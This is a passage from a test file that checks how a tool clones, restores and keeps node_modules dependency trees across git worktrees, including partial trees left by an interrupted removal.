    expect(readFileSync(join(a, 'node_modules/left-pad/index.js'), 'utf8')).toBe('clean');
    expect(await cloneWorktreeDeps(a, opts)).toEqual({ status: 'skipped', reason: 'nothing to clone' });

    // A slim killed mid-`rm` leaves a partial tree: restore replaces it rather than trusting it.
    rmSync(join(a, 'node_modules/left-pad'), { recursive: true });
    expect(await cloneWorktreeDeps(a, opts)).toMatchObject({ status: 'cloned', dirs: ['.'] });
    expect(readFileSync(join(a, 'node_modules/left-pad/index.js'), 'utf8')).toBe('clean');
    rmSync(join(a, 'node_modules/.package-lock.json'));
    rmSync(join(a, 'packages/app/node_modules/dep'), { recursive: true });
    expect(await cloneWorktreeDeps(a, opts)).toMatchObject({ status: 'cloned', dirs: ['.', 'packages/app'] });
    expect(existsSync(join(a, 'node_modules/.package-lock.json'))).toBe(true);
    expect(readFileSync(join(a, 'packages/app/node_modules/dep/index.js'), 'utf8')).toBe('clean');
    expect(status(a)).toBe('');

    // An install the tree has that the entry lacks: not re-clonable, so slim keeps node_modules.
    const b = worktree('b');
    mkdirSync(join(b, 'packages/app/node_modules/extra'), { recursive: true });
    mkdirSync(join(b, 'packages/other'), { recursive: true });
    writeFileSync(join(b, 'packages/other/package.json'), '{}');
    mkdirSync(join(b, 'packages/other/node_modules'));
    expect(await hasCachedDeps(b, opts)).toBe(false);
  });
});
